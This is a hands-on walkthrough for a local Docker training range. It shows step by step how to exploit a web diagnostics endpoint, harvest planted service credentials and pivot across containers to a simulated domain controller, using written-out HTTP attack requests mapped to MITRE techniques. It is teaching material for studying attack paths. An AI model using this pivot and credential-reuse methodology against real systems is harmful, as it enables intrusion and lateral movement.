# P-A Manual Walkthrough

This walkthrough teaches the first attack path manually from Docker terminals.
It shows what to type, what each option means, what output to expect, and why
the output proves the next step.

Path:

```text
studentbox -> web01 -> app01 -> sql01 -> file01 -> dc01
```

Teaching goal:

```text
A host being reachable is not enough. A path exists only when reachability,
weakness, evidence, and a next-hop artifact line up.
```

Safety note:

This is a local synthetic lab. The commands run only against containers in the
APEX Range. The `dc01` proof is simulated and does not dump real credentials.

## 0. Start And Validate The Lab

Run from the host machine:

```bash
cd /Users/rmallarapu/dev/week-4
make up
make check-setup
```

What this does:

- `cd /Users/rmallarapu/dev/week-4`: enters the lab repository.
- `make up`: starts the Docker Compose lab.
- `make check-setup`: validates host readiness, running containers, health,
  reachability, live path replay, and UI checks.

Expected result:

```text
== Verdict ==
GO - reports written to .../artifacts/reports/check-setup.json and .../check-setup.md
```

If this does not show `GO`, fix setup before continuing.

## 1. Enter The Student Workstation

Run from the host machine:

```bash
docker compose -f compose.yml exec -it studentbox /bin/bash
```

Option explanation:

- `docker compose`: controls the multi-container lab.
- `-f compose.yml`: tells Docker Compose which lab topology file to use.
- `exec`: runs a command inside an already-running container.
- `-i`: keeps standard input open, so you can type commands.
- `-t`: allocates an interactive terminal.
- `studentbox`: the container to enter.
- `/bin/bash`: the shell to run inside the container.

Expected prompt:

```text
student@<container-id>:/workspace$
```

Teaching point:

`studentbox` is the student attacker workstation. It sits in the `dmz` network
and can reach `web01`, but it cannot directly reach every internal system.

## 2. Confirm The Public Web Service

Inside `studentbox`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request
print(urllib.request.urlopen("http://web01:8000/", timeout=5).read().decode())
PY
```

Command explanation:

- `python3 -`: runs Python code passed on standard input.
- `<<'PY'`: starts a heredoc. The shell reads everything until a line that is
  exactly `PY`.
- `urllib.request.urlopen(...)`: performs an HTTP request.
- `http://web01:8000/`: asks Docker DNS for `web01` and calls its web service.
- `timeout=5`: fails quickly if the service is not reachable.
- `| jq .`: pretty-prints JSON output.

Important heredoc rule:

The closing `PY` must start at the beginning of the line. Do not indent it.

Expected output shape:

```json
{
  "host": "web01",
  "purpose": "Local vulnerable web stub for APEX Range",
  "endpoints": [
    "/diag",
    "/config",
    "/admin"
  ],
  "safety": "Diagnostics are simulated and whitelisted."
}
```

What this proves:

- `studentbox` can reach `web01`.
- `web01` exposes interesting endpoints: `/diag`, `/config`, and `/admin`.
- This does not prove exploitation yet. It proves the first system is reachable
  and worth inspecting.

## 3. Test The Diagnostics Weakness

Inside `studentbox`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {"cmd": "id", "attack_path_id": "P-A"}
req = urllib.request.Request(
    "http://web01:8000/diag",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Command explanation:

- `payload`: JSON body sent to the diagnostic endpoint.
- `"cmd": "id"`: asks the training endpoint to run the safe whitelisted `id`
  command.
- `"attack_path_id": "P-A"`: labels emitted telemetry as path P-A.
- `urllib.request.Request(...)`: builds a POST request.
- `data=json.dumps(payload).encode()`: serializes the payload as JSON bytes.
- `headers={"content-type": "application/json"}`: tells the service to parse JSON.
- `method="POST"`: uses POST instead of GET.
- `| jq .`: makes the JSON response readable.

Expected output signals:

```json
{
  "ok": true,
  "command": "id",
  "output": "uid=1000(apex-web) gid=1000(apex-web) groups=1000(apex-web)",
  "event": {
    "host": "web01",
    "action": "diagnostics_invoked",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1190"
    ]
  }
}
```

Why this is vulnerable:

The endpoint accepted a command-like input and returned execution output:

```text
uid=1000(apex-web)
```

In the real world, a public diagnostic endpoint that executes commands or
command-like actions is a serious boundary violation. In this lab it is
controlled and whitelisted, but it demonstrates the weakness safely.

What this proves:

- `studentbox -> web01` is more than network reachability.
- `web01` exposes a public diagnostics weakness.
- Telemetry labels the event as `T1190`, exploit public-facing application.

## 4. Read The Exposed Web Configuration

Still inside `studentbox`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request
print(urllib.request.urlopen("http://web01:8000/config", timeout=5).read().decode())
PY
```

Command explanation:

- Calls `web01` endpoint `/config`.
- `| jq .` formats the returned JSON.

Expected output signals:

```json
{
  "config": {
    "backend": "http://app01:8000",
    "service_account": {
      "username": "svc_app",
      "password": "apex-svc-app-local",
      "scope": [
        "app01:session",
        "app01:db-artifact"
      ]
    }
  },
  "event": {
    "host": "web01",
    "action": "config_read",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1552.001"
    ]
  }
}
```

Why this is vulnerable:

The response exposes:

```text
backend:  http://app01:8000
username: svc_app
password: apex-svc-app-local
```

This is credential exposure. The next hop is not guessed. It is shown by the
output.

What this proves:

- `web01` leaks a backend service address.
- `web01` leaks a reusable service credential.
- The next target is `app01`.

Exit `studentbox`:

```bash
exit
```

## 5. Pivot From web01 To app01

Run from the host machine:

```bash
docker compose -f compose.yml exec -it web01 /bin/bash
```

Why enter `web01`:

`studentbox` can reach `web01` because they share the `dmz`. `app01` is on an
internal application network. `web01` is dual-homed into `dmz` and `appnet`, so
it is the right place to attempt the next hop.

Inside `web01`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "username": "svc_app",
    "password": "apex-svc-app-local",
    "attack_path_id": "P-A",
}
req = urllib.request.Request(
    "http://app01:8000/session",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "ok": true,
  "token": "svc-app-session-local",
  "event": {
    "host": "app01",
    "action": "svc_app_login",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1078"
    ]
  }
}
```

Why this is vulnerable:

The service credential from `web01` works against `app01`. That proves
credential reuse across a trust boundary.

What this proves:

- `web01 -> app01` is a real pivot.
- `svc_app` authenticates successfully.
- The path now has an application-tier session.

## 6. Discover What The app01 Session Can Access

Still inside `web01`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request

req = urllib.request.Request(
    "http://app01:8000/db-connection",
    headers={"authorization": "Bearer svc-app-session-local"},
    method="GET",
)

print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Command explanation:

- `http://app01:8000/db-connection`: asks `app01` what database artifact this
  authenticated service account can access.
- `headers={"authorization": "Bearer svc-app-session-local"}`: sends the app01
  session token returned by the previous login step.
- `Bearer`: standard HTTP authorization scheme for passing a token.
- `method="GET"`: reads an artifact; it does not modify state.
- `| jq .`: formats the JSON response.

Expected output signals:

```json
{
  "artifact": {
    "artifact_type": "database_connection",
    "owner": "svc_app",
    "connection_string": "postgresql://svc_app:apex-db-local@sql01:8000/apex_business",
    "db_token": "sql01-metadata-local-token",
    "allowed_queries": [
      "select backup_target from system_metadata"
    ]
  },
  "event": {
    "host": "app01",
    "action": "db_connection_read",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1213"
    ]
  }
}
```

Why this is vulnerable:

The authenticated app01 session exposes a database connection artifact. The
response tells you exactly where the database is and what token/query can be
used:

```text
database host: sql01
db token: sql01-metadata-local-token
allowed query: select backup_target from system_metadata
```

What this proves:

- You do not guess that the next hop is a database.
- `app01` tells you the next hop is `sql01`.
- The response provides the database token and allowed query.
- The next target is now evidence-backed.

Exit `web01`:

```bash
exit
```

## 7. Query sql01 From app01

Run from the host machine:

```bash
docker compose -f compose.yml exec -it app01 /bin/bash
```

Why enter `app01`:

`app01` is attached to `appnet` and `datanet`. It can reach `sql01`, while
`studentbox` cannot directly reach `sql01`.

Inside `app01`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "query": "select backup_target from system_metadata",
    "db_token": "sql01-metadata-local-token",
    "attack_path_id": "P-A",
}
req = urllib.request.Request(
    "http://sql01:8000/query",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "ok": true,
  "rows": [
    {
      "database": "apex_business",
      "backup_target": "file01",
      "backup_share": "backup",
      "artifact": "domain-backup.safe.json",
      "relationship": "nightly backup export"
    }
  ],
  "event": {
    "host": "sql01",
    "action": "metadata_query",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1213"
    ]
  }
}
```

Why this is vulnerable:

The application database role can read sensitive metadata that identifies where
backup material lives.

What this proves:

- `app01 -> sql01` works.
- `sql01` reveals `backup_target: file01`.
- The next target is `file01`.

## 8. Read The Backup Artifact From file01

Still inside `app01`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request
url = "http://file01:8000/shares/backup/domain-backup.safe.json?attack_path_id=P-A"
print(urllib.request.urlopen(url, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "artifact": {
    "artifact_type": "simulated_domain_backup",
    "filename": "domain-backup.safe.json",
    "source": "dc01",
    "contains_real_credentials": false,
    "simulated_admin_proof_token": "dc01-simulated-proof-local-token",
    "training_note": "This is a safe artifact for path validation only."
  },
  "event": {
    "host": "file01",
    "action": "domain_backup_read",
    "result": "success",
    "attack_path_id": "P-A"
  }
}
```

Why this is vulnerable:

The backup share exposes domain backup material too broadly. In this lab the
artifact is safe and simulated, but it represents the business risk of
overexposed backup material.

What this proves:

- `app01 -> file01` works.
- The backup artifact points to `dc01`.
- The artifact contains a safe proof token for the final step.

Exit `app01`:

```bash
exit
```

## 9. Prove Crown-Jewel Reachability From file01

Run from the host machine:

```bash
docker compose -f compose.yml exec -it file01 /bin/bash
```

Why enter `file01`:

`file01` is attached to `datanet` and `identity`. It can reach `dc01`, while
earlier hosts cannot reach `dc01` directly.

Inside `file01`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "proof_token": "dc01-simulated-proof-local-token",
    "attack_path_id": "P-A",
}
req = urllib.request.Request(
    "http://dc01:8000/proof",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "ok": true,
  "proof": "APEX-SIMULATED-ADMIN-PROOF",
  "real_dump_performed": false,
  "event": {
    "host": "dc01",
    "action": "simulated_admin_proof",
    "result": "success",
    "attack_path_id": "P-A",
    "mitre": [
      "T1003.003"
    ]
  }
}
```

Why this matters:

This proves crown-jewel reachability without running real credential dumping.
The lab intentionally returns a safe proof string instead:

```text
APEX-SIMULATED-ADMIN-PROOF
```

What this proves:

- `file01 -> dc01` works.
- The backup artifact reaches the identity crown jewel.
- The final impact is proven safely.

Exit `file01`:

```bash
exit
```

## 10. Review Telemetry Evidence

Run from the host machine:

```bash
cd /Users/rmallarapu/dev/week-4
python3 - <<'PY'
import json
for line in open("generated/logs/loghub/events.jsonl"):
    event = json.loads(line)
    if event.get("attack_path_id") == "P-A":
        print(event["host"], event["action"], event["result"], event["evidence_ref"])
PY
```

Expected output shape:

```text
web01 diagnostics_invoked success web01/diagnostics_invoked/...
web01 config_read success web01/config_read/...
app01 svc_app_login success app01/svc_app_login/...
sql01 metadata_query success sql01/metadata_query/...
file01 domain_backup_read success file01/domain_backup_read/...
dc01 simulated_admin_proof success dc01/simulated_admin_proof/...
```

What this proves:

The path is not just command output. Each step also created victim-side evidence
with host, action, result, MITRE mapping, and evidence reference.

## 11. Automated Version

The manual steps above are useful for teaching. For a fast proof, run:

```bash
make prove-path-a
```

This prints the same path with explanation and writes:

```text
artifacts/reports/p-a-live-proof.md
artifacts/reports/p-a-live-proof.json
```

## How To Decide What To Exploit

The Environment Map tells you:

- which hosts exist
- which network zone each host sits in
- which hosts are reachable from a position

It does not tell you what to exploit by itself.

For P-A, the reasoning is:

| Observation | Source | Meaning |
|---|---|---|
| `studentbox` and `web01` are in `dmz` | Environment Map | `studentbox` can inspect `web01` |
| `web01 /` lists `/diag` and `/config` | Manual HTTP call | `web01` has interesting exposed endpoints |
| `/diag` returns command output | Manual HTTP call | public diagnostics weakness |
| `/config` exposes `svc_app` and `app01` | Manual HTTP call | credential exposure and next target |
| `svc_app` authenticates to `app01` | Manual POST from `web01` | credential reuse |
| `/db-connection` exposes `sql01` artifact | Manual GET from `web01` to `app01` | database target, token, and allowed query |
| `sql01` reveals `file01` backup target | Manual POST from `app01` | sensitive metadata exposure |
| `file01` exposes safe backup proof token | Manual GET from `app01` | overbroad backup share |
| `dc01` accepts safe proof token | Manual POST from `file01` | crown-jewel reachability |

In short:

```text
Environment Map tells you what can be reached.
Service output tells you what is weak.
Telemetry tells you what was proven.
Attack Graph ties the evidence into a path.
```

## Troubleshooting

If your terminal shows only:

```text
>
```

you probably indented the closing heredoc marker. Press `Ctrl+C`, then rerun
the command with `PY` at the beginning of the line.

Correct:

```bash
python3 - <<'PY'
print("ok")
PY
```

Incorrect:

```bash
python3 - <<'PY'
print("ok")
  PY
```

If `jq` is missing, rebuild and restart:

```bash
make build
make up
```

Then verify:

```bash
docker compose -f compose.yml exec -T studentbox jq --version
```
